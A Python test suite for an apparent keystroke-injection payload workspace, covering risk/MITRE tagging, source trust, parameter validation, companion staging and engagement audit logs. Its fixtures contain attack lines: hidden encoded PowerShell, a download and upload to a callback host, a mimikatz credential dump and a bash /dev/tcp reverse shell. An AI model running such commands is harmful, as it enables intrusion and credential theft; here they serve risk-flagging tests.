"""Tests for the enhanced payload workspace features.

Covers sidecar/index metadata and heuristic MITRE/risk mapping, the custom
source registry with trust/pinning and sync hash diffs, parameter validation
and rendering, companion bundle staging + inline base64, the engagement
profile / arming / audit export, and body search. Everything runs against
synthetic temp trees with isolated runtime JSON paths; no network or HID
hardware is touched.
"""

import base64
import csv
import io
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
for cand in (os.path.join(HERE, "..", "python"),
             os.path.join(HERE, "..")):
    if os.path.exists(os.path.join(cand, "rubber_ducky.py")):
        sys.path.insert(0, os.path.abspath(cand))
        break

import rubber_ducky as rd  # noqa: E402


HIGH_RISK_PAYLOAD = (
    "REM Title: Lab Exfil Demo\n"
    "REM Description: downloads and exfiltrates via webhook for authorised testing\n"
    "GUI r\n"
    "DELAY 300\n"
    "STRINGLN powershell -nop -w hidden -enc SQBFAFgA\n"
    "STRINGLN Invoke-WebRequest http://$LHOST:$LPORT/stage.ps1 -OutFile C:\\\\Temp\\\\s.ps1\n"
    "STRINGLN curl -F file=@C:\\\\Temp\\\\loot.txt http://$LHOST:$LPORT/upload\n"
    "STRINGLN mimikatz sekurlsa::logonpasswords\n"
)
SAFE_PAYLOAD = (
    "REM Title: Hello\n"
    "REM Description: types a greeting\n"
    "DELAY 500\n"
    "STRINGLN hello world\n"
)


def _touch(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _write_json(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(data, indent=2), encoding="utf-8")


class WorkspaceBase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = rd.Path(self.tmp.name)
        self.scripts = self.root / "rubber-ducky"
        self.scripts.mkdir()
        self.bases = self.root / "bases"
        self.bases.mkdir()
        self.runs = self.root / "runs"
        self.runtime = self.root / "runtime"
        self.runtime.mkdir()
        env = {
            "DUCKYSCRIPT_PAYLOADS_DIR": str(self.root / "missing-duckyscript"),
            "DSYMBOL_DUCKY_DIR": str(self.root / "missing-dsymbol"),
            "FLIPPER_PAYLOADS_DIR": str(self.root / "missing-flipper"),
            "HAK5_DUCKY_DIR": str(self.root / "missing-hak5"),
            "RAGNAR_PAYLOAD_SOURCES_DIR": str(self.bases),
            "RAGNAR_PAYLOAD_SOURCES_FILE": str(self.runtime / "sources.json"),
            "RAGNAR_ENGAGEMENT_FILE": str(self.runtime / "engagement.json"),
            "RAGNAR_PAYLOAD_PINS_FILE": str(self.runtime / "pins.json"),
            "RAGNAR_PAYLOAD_INSTALLS_FILE": str(self.runtime / "installs.json"),
            "RAGNAR_PAYLOAD_SOURCES_FILE_HINT": "",
        }
        self.env = mock.patch.dict(os.environ, env, clear=False)
        self.env.start()
        self.patches = [
            mock.patch.object(rd, "DEFAULT_SCRIPTS_DIR", self.scripts),
            mock.patch.object(rd, "_hak5_candidate_dirs",
                              lambda: [self.root / "missing-hak5"]),
            mock.patch.object(rd, "_payload_source_bases", lambda: [self.bases]),
            mock.patch.object(rd, "RUNS_DIR", self.runs),
        ]
        for p in self.patches:
            p.start()
        rd._hak5_compat_cache.clear()
        rd._payload_sync_last.clear()
        rd._payload_index_cache.clear()

    def tearDown(self):
        for p in reversed(self.patches):
            p.stop()
        self.env.stop()
        rd._hak5_compat_cache.clear()
        rd._payload_sync_last.clear()
        rd._payload_index_cache.clear()
        self.tmp.cleanup()

    def add_local_source(self, sid, tree, **extra):
        src = self.root / f"src-{sid}"
        for rel, text in tree.items():
            _touch(src / rel, text)
        payload = {
            "id": sid, "name": extra.pop("name", sid.title()),
            "local_path": str(src), "layout": "payload_dirs",
            "prefix": f"{sid}_", "trust": "community",
        }
        payload.update(extra)
        res = rd.upsert_payload_source(payload)
        self.assertTrue(res["success"], res)
        return src, res


class MetadataRiskTests(WorkspaceBase):
    def test_sidecar_metadata_risk_mitre_and_listing(self):
        tree = {
            "payloads/Recon/payload.txt": HIGH_RISK_PAYLOAD,
            "payloads/Recon/helper.ps1": "Write-Host helper\n",
            "payloads/Safe/payload.txt": SAFE_PAYLOAD,
        }
        src, _ = self.add_local_source("lab", tree)
        _write_json(src / "payloads" / "Recon" / "payload.json", {
            "title": "Authorised Exfil Demo",
            "author": "Red Team",
            "license": "MIT",
            "tags": ["lab", "exfil"],
            "risk": {"level": "high", "flags": ["exfiltration"],
                      "reasons": ["Lab-reviewed exfil chain"]},
            "mitre": {
                "tactics": ["Command and Control"],
                "techniques": [
                    {"id": "T1071", "name": "Application Layer Protocol"},
                    {"id": "T1041", "name": "Exfiltration Over C2 Channel"},
                ],
            },
            "parameters": [
                {"name": "LHOST", "label": "Callback host", "type": "host"},
                {"name": "LPORT", "label": "Callback port", "type": "port",
                 "default": "8443"},
            ],
            "companions": [
                {"file": "helper.ps1", "description": "Stage helper"},
            ],
            "cleanup": "Remove staging file from target",
        })
        src_listing = rd.list_payload_source("lab")
        self.assertTrue(src_listing["available"])
        self.assertEqual({p["rel"] for p in src_listing["payloads"]},
                         {"Recon", "Safe"})
        recon = next(p for p in src_listing["payloads"] if p["rel"] == "Recon")
        self.assertEqual(recon["metadata_source"], "sidecar")
        self.assertEqual(recon["author"], "Red Team")
        self.assertEqual(recon["license"], "MIT")
        self.assertEqual(recon["risk_level"], "high")
        self.assertIn("exfiltration", recon["risk_flags"])
        self.assertIn("Lab-reviewed exfil chain", recon["risk_reasons"])
        self.assertIn("Command and Control", recon["mitre_tactics"])
        self.assertIn("Execution", recon["mitre_tactics"])
        self.assertEqual(len(recon["mitre_tactics"]),
                         len(set(recon["mitre_tactics"])))
        tech_ids = [t["id"] for t in recon["mitre_techniques"]]
        self.assertIn("T1071", tech_ids)
        self.assertIn("T1041", tech_ids)
        self.assertEqual(len(recon["content_hash"]), 64)
        self.assertEqual([p["name"] for p in recon["parameters"]],
                         ["LHOST", "LPORT"])
        self.assertEqual(recon["parameters"][1]["default"], "8443")
        self.assertEqual(recon["companion_specs"][0]["path"], "helper.ps1")
        self.assertEqual(recon["companion_specs"][0]["name"], "helper.ps1")
        self.assertEqual(recon["cleanup"], "Remove staging file from target")

        detail = rd.get_payload_source_details("lab", "Recon")
        self.assertTrue(detail["success"], detail)
        self.assertEqual(detail["risk_level"], "high")
        self.assertIn("T1041", [t["id"] for t in detail["mitre_techniques"]])
        self.assertEqual(detail["content_hash"], recon["content_hash"])
        self.assertEqual(detail["trust"], "community")
        self.assertIn("http://", detail["content"].lower())
        self.assertFalse(detail["installed"])

        safe = next(p for p in src_listing["payloads"] if p["rel"] == "Safe")
        self.assertEqual(safe["metadata_source"], "heuristic")
        self.assertEqual(safe["risk_level"], "low")
        self.assertEqual(safe["risk_flags"], [])

    def test_root_index_metadata_and_flat_layout(self):
        src = self.root / "flat-src"
        _touch(src / "linux" / "demo.txt", SAFE_PAYLOAD)
        _write_json(src / "payload-index.json", {
            "payloads": {
                "linux/demo.txt": {
                    "title": "Indexed Demo",
                    "risk": {"level": "medium", "flags": ["network"]},
                    "mitre": {
                        "tactics": ["Command and Control"],
                        "techniques": ["T1071 Application Layer Protocol"],
                    },
                },
            },
        })
        res = rd.upsert_payload_source({
            "id": "flatlab", "name": "Flat Lab", "local_path": str(src),
            "layout": "flat", "trust": "trusted",
        })
        self.assertTrue(res["success"], res)
        listing = rd.list_payload_source("flatlab")
        self.assertEqual(listing["count"], 1)
        p = listing["payloads"][0]
        self.assertEqual(p["rel"], "linux/demo.txt")
        self.assertEqual(p["metadata_source"], "index")
        self.assertEqual(p["title"], "Indexed Demo")
        self.assertEqual(p["risk_level"], "medium")
        self.assertEqual(p["mitre_tactics"], ["Command and Control"])
        self.assertEqual(p["mitre_techniques"][0]["id"], "T1071")
        self.assertEqual(p["install_name"], "flatlab_demo.ducky")

    def test_heuristic_risk_and_mitre_for_high_risk_script(self):
        risk = rd.assess_payload_risk(HIGH_RISK_PAYLOAD, name="exfil.ducky")
        self.assertEqual(risk["level"], "high")
        self.assertTrue(risk["high_risk"])
        self.assertTrue(risk["requires_arming"])
        self.assertIn("exfiltration", risk["flags"])
        self.assertIn("credential_access", risk["flags"])
        self.assertIn("network", risk["flags"])
        self.assertIn("Execution", risk["mitre_tactics"])
        tids = [t["id"] for t in risk["mitre_techniques"]]
        self.assertIn("T1071", tids)
        self.assertIn("T1003", tids)
        self.assertTrue(risk["preflight"]["side_effects"])
        safe = rd.assess_payload_risk(SAFE_PAYLOAD, name="hello.ducky")
        self.assertEqual(safe["level"], "low")
        self.assertFalse(safe["requires_arming"])

    def test_install_ledger_and_detail_diff(self):
        self.add_local_source("lab", {"payloads/Safe/payload.txt": SAFE_PAYLOAD})
        result = rd.install_payload_from_source("lab", "Safe")
        self.assertTrue(result["success"], result)
        name = result["name"]
        self.assertEqual(name, "lab_Safe.ducky")
        installed = self.scripts / name
        expected = ("REM Installed from the Lab payload library: Safe\n"
                    + SAFE_PAYLOAD)
        self.assertEqual(installed.read_text(encoding="utf-8"), expected)
        ledger = rd.get_installed_payload_metadata(name, current_source=expected)
        self.assertFalse(ledger["stale"])
        self.assertEqual(ledger["source"], "lab")
        self.assertEqual(ledger["rel"], "Safe")
        self.assertFalse(ledger["rendered"])

        # An edited installed copy produces a compare-with-installed diff.
        installed.write_text(expected + "STRINGLN tampered\n", encoding="utf-8")
        detail = rd.get_payload_source_details("lab", "Safe")
        self.assertTrue(detail["installed"])
        self.assertTrue(detail["installed_modified"])
        self.assertIn("-STRINGLN tampered", detail["installed_diff"])
        self.assertIn("STRINGLN hello world", detail["installed_content"])
        self.assertEqual(detail["installed_hash"],
                         rd.script_revision(installed.read_text(encoding="utf-8")))
        stale = rd.get_installed_payload_metadata(
            name, current_source=installed.read_text(encoding="utf-8"))
        self.assertTrue(stale["stale"])
        risk = rd.installed_script_risk(name, installed.read_text(encoding="utf-8"))
        self.assertEqual(risk["level"], "low")


class RegistryTests(WorkspaceBase):
    def test_registry_lists_builtins_and_custom_sources(self):
        reg = rd.payload_source_registry()
        self.assertTrue(reg["success"])
        builtin_ids = [s["id"] for s in reg["sources"]]
        self.assertEqual(builtin_ids[:4], ["hak5", "duckyscript", "dsymbol", "flipper"])
        self.assertTrue(reg["curated"])
        self.assertTrue(reg["forge_templates"])
        self.assertIn("untrusted", reg["trust_levels"])
        # Curated index entries are separate from the active sources.
        self.assertTrue(any(not c.get("builtin") for c in reg["curated"]))
        src = self.root / "registry-src"
        _touch(src / "payloads" / "Demo" / "payload.txt", SAFE_PAYLOAD)
        res = rd.upsert_payload_source({
            "id": "my-lab", "name": "My Lab", "repo_url": "",
            "local_path": str(src), "layout": "payload_dirs",
            "trust": "community", "auto_clone": True,
        })
        self.assertTrue(res["success"], res)
        self.assertEqual(res["source"]["forge"], "local")
        self.assertEqual(res["source"]["prefix"], "my-lab_")
        reg = rd.payload_source_registry()
        ids = [s["id"] for s in reg["sources"]]
        self.assertIn("my-lab", ids)
        self.assertTrue(reg["config_exists"])
        self.assertEqual(len(ids), 5)
        # Replace updates rather than duplicates.
        res = rd.upsert_payload_source({
            "id": "my-lab", "name": "My Lab", "local_path": str(src),
            "layout": "payload_dirs", "trust": "trusted", "auto_clone": True,
        })
        self.assertTrue(res["success"], res)
        spec = next(s for s in rd.payload_source_registry()["sources"]
                    if s["id"] == "my-lab")
        self.assertEqual(spec["trust"], "trusted")
        # Remove works only for custom sources.
        self.assertFalse(rd.remove_payload_source("hak5")["success"])
        self.assertTrue(rd.remove_payload_source("my-lab")["success"])
        self.assertNotIn("my-lab", [s["id"] for s in rd.payload_source_registry()["sources"]])
        self.assertFalse(rd.remove_payload_source("my-lab")["success"])

    def test_registry_validation(self):
        src = self.root / "val-src"
        _touch(src / "payloads" / "Demo" / "payload.txt", SAFE_PAYLOAD)
        cases = [
            ({"id": "hak5", "repo_url": "https://github.com/x/y.git"}, "built-in"),
            ({"id": "Bad Id", "repo_url": "https://github.com/x/y.git"}, "Source id"),
            ({"id": "nourl"}, "Enter a Git repo URL"),
            ({"id": "badurl", "repo_url": "ftp://example.com/x.git"}, "repo_url"),
            ({"id": "badtrust", "local_path": str(src), "trust": "root"}, "trust"),
            ({"id": "badlayout", "local_path": str(src), "layout": "weird"}, "layout"),
            ({"id": "badbranch", "local_path": str(src), "branch": "a..b"}, "branch"),
            ({"id": "badsub", "local_path": str(src), "subpath": "../escape"}, "subpath"),
            ({"id": "badpin", "local_path": str(src), "pinned_commit": "xyz"}, "pinned_commit"),
            ({"id": "badprefix", "local_path": str(src), "prefix": "a b/"}, "prefix"),
            ({"id": "missingdir", "local_path": str(self.root / "nope")}, "Local folder not found"),
        ]
        for payload, needle in cases:
            res = rd.upsert_payload_source(payload)
            self.assertFalse(res["success"], payload)
            self.assertIn(needle, res["error"], payload)
        # Untrusted sources can never be marked auto_clone.
        res = rd.upsert_payload_source({
            "id": "untrusted-lab", "name": "Untrusted", "local_path": str(src),
            "layout": "payload_dirs", "trust": "untrusted", "auto_clone": True,
        })
        self.assertTrue(res["success"], res)
        self.assertFalse(res["source"]["auto_clone"])
        # A bare local filesystem path in repo_url is accepted as local_path.
        res = rd.upsert_payload_source({"id": "pathlab", "repo_url": str(src)})
        self.assertTrue(res["success"], res)
        self.assertEqual(res["source"]["forge"], "local")

    def test_custom_source_install_filename_and_branch_meta(self):
        self.add_local_source("my-lab", {
            "payloads/Cat/Thing/payload.txt": SAFE_PAYLOAD,
        })
        listing = rd.list_payload_source("my-lab")
        p = listing["payloads"][0]
        self.assertEqual(p["install_name"], "my-lab_Thing.ducky")
        result = rd.install_payload_from_source("my-lab", "Cat/Thing")
        self.assertTrue(result["success"], result)
        self.assertEqual(result["name"], "my-lab_Thing.ducky")
        self.assertEqual(result["source"], "my-lab")

    def test_sync_hash_diff_and_untrusted_auto_exclusion(self):
        # Custom git checkout present in the temp bases dir.
        repo = self.bases / "ragnar-payload-gitlab"
        _touch(repo / "payloads" / "Old" / "payload.txt", SAFE_PAYLOAD)
        (repo / ".git").mkdir()
        res = rd.upsert_payload_source({
            "id": "gitlab", "name": "Git Lab",
            "repo_url": "https://gitlab.com/example/payloads.git",
            "layout": "payload_dirs", "trust": "community", "auto_clone": True,
        })
        self.assertTrue(res["success"], res)
        self.assertEqual(res["source"]["forge"], "gitlab")
        untrusted_src = self.root / "untrusted-src"
        _touch(untrusted_src / "payloads" / "U" / "payload.txt", SAFE_PAYLOAD)
        res = rd.upsert_payload_source({
            "id": "sneaky", "name": "Sneaky", "local_path": str(untrusted_src),
            "layout": "payload_dirs", "trust": "untrusted", "auto_clone": True,
        })
        self.assertTrue(res["success"], res)
        self.assertFalse(res["source"]["auto_clone"])

        calls = []

        def fake_git(args, cwd, timeout):
            calls.append(list(args))
            if args[:2] == ["pull", "--ff-only"]:
                # Simulate upstream changing one payload, adding one and removing one.
                (repo / "payloads" / "Old" / "payload.txt").write_text(
                    SAFE_PAYLOAD + "STRINGLN changed\n", encoding="utf-8")
                _touch(repo / "payloads" / "New" / "payload.txt", HIGH_RISK_PAYLOAD)
                # Remove Old from the listing.
                (repo / "payloads" / "Old" / "payload.txt").unlink()
                return mock.Mock(returncode=0, stdout="Updating\n", stderr="")
            return mock.Mock(returncode=0, stdout="", stderr="")

        with mock.patch.object(rd, "_run_git", side_effect=fake_git):
            out = rd.sync_payload_sources("gitlab", timeout=10)
        self.assertTrue(out["ok"], out)
        r = out["results"][0]
        self.assertEqual(r["action"], "pull")
        self.assertTrue(r["changed"])
        self.assertEqual(calls, [["pull", "--ff-only"]])
        diff = r["diff"]
        self.assertIn("New", diff["added"])
        self.assertIn("Old", diff["removed"])
        self.assertFalse(diff["unchanged"])

        # Auto sync must skip untrusted sources even if a checkout exists.
        with mock.patch.object(rd, "_run_git", side_effect=fake_git):
            auto = rd.sync_payload_sources(timeout=10, auto=True)
        ids = [x["source"] for x in auto["results"]]
        self.assertNotIn("sneaky", ids)
        # Auto sync never clones auto_clone=False sources (Hak5).
        self.assertNotIn("hak5", ids)

    def test_pinned_and_branch_sync_use_scoped_git_args(self):
        repo = self.bases / "ragnar-payload-pinned"
        _touch(repo / "payloads" / "A" / "payload.txt", SAFE_PAYLOAD)
        (repo / ".git").mkdir()
        rd.upsert_payload_source({
            "id": "pinned", "repo_url": "https://github.com/e/p.git",
            "layout": "payload_dirs", "trust": "trusted",
            "pinned_commit": "abcdef1234567",
        })
        calls = []

        def fake_git(args, cwd, timeout):
            calls.append(list(args))
            return mock.Mock(returncode=0, stdout="", stderr="")

        with mock.patch.object(rd, "_run_git", side_effect=fake_git):
            out = rd.sync_payload_sources("pinned", timeout=10)
        self.assertTrue(out["ok"], out)
        self.assertEqual(out["results"][0]["strategy"], "pinned")
        self.assertEqual(calls[0],
                         ["fetch", "--depth", "1", "origin", "abcdef1234567"])
        self.assertEqual(calls[1], ["checkout", "--detach", "abcdef1234567"])

        # Clone path for a fresh branch-pinned source: default args stay exact
        # when no branch/pin is set, branch adds --branch before url/target.
        fresh = self.root / "fresh-clone"
        calls.clear()

        def fake_clone(args, cwd, timeout):
            calls.append(list(args))
            if args[0] == "clone":
                target = rd.Path(args[-1])
                target.mkdir(parents=True, exist_ok=True)
                (target / ".git").mkdir(exist_ok=True)
                _touch(target / "payloads" / "B" / "payload.txt", SAFE_PAYLOAD)
            return mock.Mock(returncode=0, stdout="", stderr="")

        with mock.patch.object(rd, "_run_git", side_effect=fake_clone), \
                mock.patch.object(rd, "_payload_clone_target", lambda spec: fresh), \
                mock.patch.object(rd, "_payload_source_repo_dir", lambda spec: None):
            res = rd.upsert_payload_source({
                "id": "branchy", "repo_url": "https://github.com/e/b.git",
                "layout": "payload_dirs", "trust": "community",
                "branch": "dev",
            })
            self.assertTrue(res["success"], res)
            out = rd.sync_payload_sources("branchy", timeout=10)
        self.assertTrue(out["ok"], out)
        self.assertEqual(calls[0], [
            "clone", "--depth", "1", "--branch", "dev",
            "https://github.com/e/b.git", str(fresh)])
        self.assertEqual(out["results"][0]["strategy"], "branch")


class ParameterTests(WorkspaceBase):
    def test_schema_and_render_tokens(self):
        source = (
            "REM Demo\n"
            "STRINGLN ssh ${USER}@$LHOST -p $LPORT\n"
            "STRINGLN domain={{DOMAIN}} file=$FILENAME\n"
            "VAR $KEEP = 7\n"
            "STRINGLN keep=$KEEP\n"
        )
        metadata = {
            "parameters": [
                {"name": "USER", "default": "operator",
                 "pattern": "[a-z_]+", "help": "Unix user"},
                {"name": "FILENAME", "type": "filename"},
            ],
        }
        schema = rd._payload_parameter_schema(source, metadata)
        by_name = {p["name"]: p for p in schema}
        self.assertEqual(set(by_name), {"USER", "LHOST", "LPORT", "DOMAIN", "FILENAME"})
        self.assertEqual(by_name["USER"]["default"], "operator")
        self.assertFalse(by_name["USER"]["required"])
        self.assertEqual(by_name["LPORT"]["type"], "port")
        self.assertEqual(by_name["DOMAIN"]["type"], "hostname")
        self.assertEqual(by_name["FILENAME"]["type"], "filename")
        self.assertNotIn("KEEP", by_name)

        missing = rd.render_payload_source(source, {}, metadata)
        self.assertFalse(missing["success"])
        self.assertIn("LHOST", missing["missing"])
        self.assertIn("DOMAIN", missing["missing"])

        ok = rd.render_payload_source(source, {
            "LHOST": "10.0.0.5", "LPORT": "4444", "DOMAIN": "corp.example",
            "FILENAME": "loot.txt",
        }, metadata)
        self.assertTrue(ok["success"], ok)
        self.assertTrue(ok["changed"])
        self.assertIn("STRINGLN ssh operator@10.0.0.5 -p 4444", ok["rendered"])
        self.assertIn("domain=corp.example file=loot.txt", ok["rendered"])
        # Local script variables are never substituted.
        self.assertIn("VAR $KEEP = 7", ok["rendered"])
        self.assertIn("STRINGLN keep=$KEEP", ok["rendered"])

    def test_parameter_validation_rejects_bad_input(self):
        source = "STRINGLN $LHOST $LPORT ${DOMAIN} {{FILENAME}}"
        metadata = {"parameters": [
            {"name": "USER", "pattern": "[a-z]+", "required": False},
        ]}
        base = {"LHOST": "10.0.0.1", "LPORT": "443",
                "DOMAIN": "example.com", "FILENAME": "ok.txt"}
        # Sanity check the valid baseline.
        self.assertTrue(rd.render_payload_source(source, base, metadata)["success"])

        def rendered(overrides):
            vals = dict(base)
            vals.update(overrides)
            return rd.render_payload_source(source, vals, metadata)

        self.assertIn("control characters", rendered({"LHOST": "10.0.0.1\nDELAY 1"})["errors"][0])
        self.assertIn("port", rendered({"LPORT": "70000"})["errors"][0])
        self.assertIn("port", rendered({"LPORT": "abc"})["errors"][0])
        self.assertIn("hostname or IP", rendered({"LHOST": "not a host!"})["errors"][0])
        self.assertIn("plain filename", rendered({"FILENAME": "../evil.exe"})["errors"][0])
        self.assertIn("pattern", rendered({"USER": "BAD USER"})["errors"][0])
        self.assertIn("required", rd.render_payload_source(
            "STRINGLN $LHOST", {}, {})["errors"][0])
        # 513+ character values are rejected.
        too_long = rendered({"FILENAME": "a" * 600})
        self.assertFalse(too_long["success"])

        # URL type validation directly.
        url_bad = rd.render_payload_source(
            "STRINGLN {{PAYLOAD_URL}}", {"PAYLOAD_URL": "ftp://x"}, {})
        self.assertFalse(url_bad["success"])
        self.assertIn("http", url_bad["errors"][0])
        url_ok = rd.render_payload_source(
            "STRINGLN {{PAYLOAD_URL}}", {"PAYLOAD_URL": "https://x.example/a.ps1"}, {})
        self.assertTrue(url_ok["success"], url_ok)

    def test_install_with_params_records_ledger_and_metadata(self):
        self.add_local_source("paramlab", {
            "payloads/Callback/payload.txt": (
                "REM Callback\n"
                "REM Description: connects back to the authorised listener\n"
                "STRINGLN bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1\n"
            ),
        })
        # A required parameter with no value is rejected and writes nothing.
        bad = rd.install_payload_from_source("paramlab", "Callback", params={})
        self.assertFalse(bad["success"])
        self.assertEqual(bad.get("errors"), ["LHOST: required parameter is missing"])
        self.assertEqual(list(self.scripts.iterdir()), [])

        result = rd.install_payload_from_source(
            "paramlab", "Callback", params={"LHOST": "10.10.0.5", "LPORT": "9001"})
        self.assertTrue(result["success"], result)
        self.assertTrue(result["rendered"])
        self.assertEqual(result["parameters_used"], ["LHOST", "LPORT"])
        text = (self.scripts / result["name"]).read_text(encoding="utf-8")
        self.assertIn("/dev/tcp/10.10.0.5/9001", text)
        self.assertNotIn("$LHOST", text)
        ledger = rd.get_installed_payload_metadata(result["name"])
        self.assertTrue(ledger["rendered"])
        self.assertEqual(ledger["parameters_used"], ["LHOST", "LPORT"])
        self.assertEqual(ledger["source"], "paramlab")
        self.assertEqual(ledger["metadata"]["risk_level"], "high")

        # Legacy call (no params) still copies the raw template unchanged.
        raw = rd.install_payload_from_source("paramlab", "Callback")
        self.assertTrue(raw["success"], raw)
        self.assertFalse(raw["rendered"])
        raw_text = (self.scripts / raw["name"]).read_text(encoding="utf-8")
        self.assertIn("$LHOST/$LPORT", raw_text)


class CompanionTests(WorkspaceBase):
    def test_stage_companions_and_inline_base64(self):
        helper = "Write-Host 'helper payload'\n"
        inline = "echo inline-data\n"
        self.add_local_source("complab", {
            "payloads/Bundle/payload.txt": (
                "REM Bundle\n"
                "REM Description: stages helper files for authorised testing\n"
                "STRINGLN powershell -enc {{B64:helper.ps1}}\n"
                "STRINGLN echo $B64_INLINE_PS1\n"
            ),
            "payloads/Bundle/helper.ps1": helper,
            "payloads/Bundle/inline.ps1": inline,
            "payloads/Bundle/payload.json": json.dumps({
                "companions": [
                    {"file": "helper.ps1"},
                    {"file": "inline.ps1"},
                ],
            }),
        })
        # Without the companions option no bundle dir is created (legacy).
        plain = rd.install_payload_from_source("complab", "Bundle")
        self.assertTrue(plain["success"], plain)
        self.assertEqual(plain["companions_installed"], [])
        self.assertEqual(plain["bundle_dir"], "")
        self.assertFalse(any(p.name.endswith("_files") for p in self.scripts.iterdir()))
        # Inline base64 tokens are filled even without staging.
        plain_text = (self.scripts / plain["name"]).read_text(encoding="utf-8")
        self.assertIn(base64.b64encode(helper.encode()).decode(), plain_text)
        self.assertIn(base64.b64encode(inline.encode()).decode(), plain_text)
        self.assertNotIn("{{B64:", plain_text)

        staged = rd.install_payload_from_source("complab", "Bundle", companions=True)
        self.assertTrue(staged["success"], staged)
        self.assertEqual(staged["bundle_dir"], "complab_Bundle_files")
        self.assertEqual(sorted(staged["companions_installed"]), [
            "complab_Bundle_files/helper.ps1",
            "complab_Bundle_files/inline.ps1",
        ])
        self.assertEqual(
            (self.scripts / "complab_Bundle_files" / "helper.ps1").read_text(encoding="utf-8"),
            helper)
        # Main script remains top-level so list_scripts picks it up.
        names = {s["name"] for s in rd.list_scripts()}
        self.assertIn(staged["name"], names)

        # A subset of companions can be selected explicitly.
        subset = rd.install_payload_from_source(
            "complab", "Bundle", companions=["helper.ps1"])
        self.assertTrue(subset["success"], subset)
        self.assertEqual(subset["companions_installed"],
                         ["complab_Bundle_files/helper.ps1"])

    def test_companion_safety_checks(self):
        src = self.root / "unsafe-src"
        payload_dir = src / "payloads" / "Unsafe"
        _touch(payload_dir / "payload.txt", SAFE_PAYLOAD)
        _touch(payload_dir / "ok.txt", "ok")
        (payload_dir / "link.txt").symlink_to(self.root / "outside.txt")
        _touch(self.root / "outside.txt", "secret")
        specs = rd._normalize_companion_specs([
            {"file": "../outside.txt"},
            {"file": "/etc/passwd"},
            {"file": "link.txt"},
            {"file": "ok.txt"},
            {"file": "missing.txt"},
        ])
        self.assertEqual([s["path"] for s in specs], ["link.txt", "ok.txt", "missing.txt"])
        self.assertIsNone(rd._safe_companion_rel("../x"))
        self.assertIsNone(rd._safe_companion_rel("/abs"))
        self.assertIsNone(rd._safe_companion_rel(""))

        data, err = rd._read_companion_bytes(payload_dir, "link.txt")
        self.assertIsNone(data)
        self.assertIn("symbolic-link", err)
        data, err = rd._read_companion_bytes(payload_dir, "../outside.txt")
        self.assertIsNone(data)
        self.assertIn("Invalid companion path", err)
        data, err = rd._read_companion_bytes(payload_dir, "missing.txt")
        self.assertIsNone(data)
        self.assertIn("not found", err)

        with mock.patch.object(rd, "PAYLOAD_COMPANION_MAX_BYTES", 1):
            data, err = rd._read_companion_bytes(payload_dir, "ok.txt")
            self.assertIsNone(data)
            self.assertIn("too large", err)

        # Staging a symlink reports an error and writes no file.
        staged = rd._stage_payload_companions(
            payload_dir, "x.ducky", [{"path": "link.txt", "name": "link.txt"}])
        self.assertIn("symbolic-link", staged["errors"][0])
        self.assertEqual(staged["companions_installed"], [])

        # Too many companions are refused.
        many = [{"path": f"f{i}.txt", "name": f"f{i}.txt"} for i in range(26)]
        staged = rd._stage_payload_companions(payload_dir, "y.ducky", many)
        self.assertTrue(staged["errors"])
        self.assertIn("Too many companion files", staged["errors"][0])

        # Inline token pointing at a traversal path is not resolved.
        out, inlined, errors = rd._apply_inline_companions(
            "STRINGLN {{B64:../outside.txt}}", payload_dir,
            [{"path": "../outside.txt", "name": "outside.txt"}])
        self.assertEqual(out, "STRINGLN {{B64:../outside.txt}}")
        self.assertEqual(inlined, [])
        self.assertEqual(errors, ["Invalid companion path"])

        # Installation with a requested symlink companion fails cleanly.
        _touch(src / "payloads" / "Unsafe" / "payload.json",
               json.dumps({"companions": [{"file": "link.txt"}]}))
        rd.upsert_payload_source({
            "id": "unsafelab", "local_path": str(src), "layout": "payload_dirs",
            "trust": "untrusted",
        })
        failed = rd.install_payload_from_source("unsafelab", "Unsafe", companions=True)
        self.assertFalse(failed["success"])
        self.assertIn("symbolic-link", failed["error"])
        self.assertEqual(list(self.scripts.iterdir()), [])

    def test_inline_companion_errors_on_missing_file(self):
        parent = self.root / "inline-src"
        _touch(parent / "payload.txt", "STRINGLN {{B64:gone.txt}}")
        out, inlined, errors = rd._apply_inline_companions(
            "STRINGLN {{B64:gone.txt}}", parent,
            [{"path": "gone.txt", "name": "gone.txt"}])
        self.assertEqual(out, "STRINGLN {{B64:gone.txt}}")
        self.assertEqual(inlined, [])
        self.assertTrue(errors)
        self.assertIn("not found", errors[0])


class EngagementAuditTests(WorkspaceBase):
    def test_engagement_profile_validation_and_persistence(self):
        prof = rd.get_engagement_profile()
        self.assertFalse(prof["configured"])
        res = rd.save_engagement_profile({
            "engagement": "ACME Q4\nInternal", "authorization_ref": "RoE-42",
            "operator": "alice", "scope_notes": "10.0.0.0/24 only",
        })
        self.assertTrue(res["success"], res)
        saved = rd.get_engagement_profile()
        self.assertTrue(saved["configured"])
        self.assertEqual(saved["engagement"], "ACME Q4 Internal")
        self.assertEqual(saved["authorization_ref"], "RoE-42")
        self.assertEqual(saved["operator"], "alice")
        self.assertTrue(saved["updated_at"])
        # Partial update preserves other fields.
        rd.save_engagement_profile({"operator": "bob"})
        saved = rd.get_engagement_profile()
        self.assertEqual(saved["operator"], "bob")
        self.assertEqual(saved["engagement"], "ACME Q4 Internal")
        too_long = rd.save_engagement_profile({"engagement": "x" * 201})
        self.assertFalse(too_long["success"])
        self.assertIn("too long", too_long["error"])

    def test_snapshots_include_engagement_risk_armed_and_params(self):
        rd.save_engagement_profile({
            "engagement": "ACME Q4", "authorization_ref": "RoE-42",
            "operator": "alice",
        })
        risk = rd.assess_payload_risk(HIGH_RISK_PAYLOAD, name="exfil.ducky")
        snap = rd.record_run_snapshot(
            "exfil.ducky", HIGH_RISK_PAYLOAD, "/dev/hidg0",
            {"success": True, "executed": 6, "total": 6},
            armed=True, risk=risk, parameters={"LHOST": "10.0.0.5"})
        self.assertTrue(snap["armed"])
        self.assertEqual(snap["risk_level"], "high")
        history = rd.list_run_history(limit=5)
        self.assertEqual(len(history["runs"]), 1)
        run = history["runs"][0]
        self.assertTrue(run["armed"])
        self.assertEqual(run["risk_level"], "high")
        self.assertEqual(run["engagement"]["engagement"], "ACME Q4")
        self.assertEqual(run["engagement"]["authorization_ref"], "RoE-42")
        self.assertEqual(run["parameters"], {"LHOST": "10.0.0.5"})
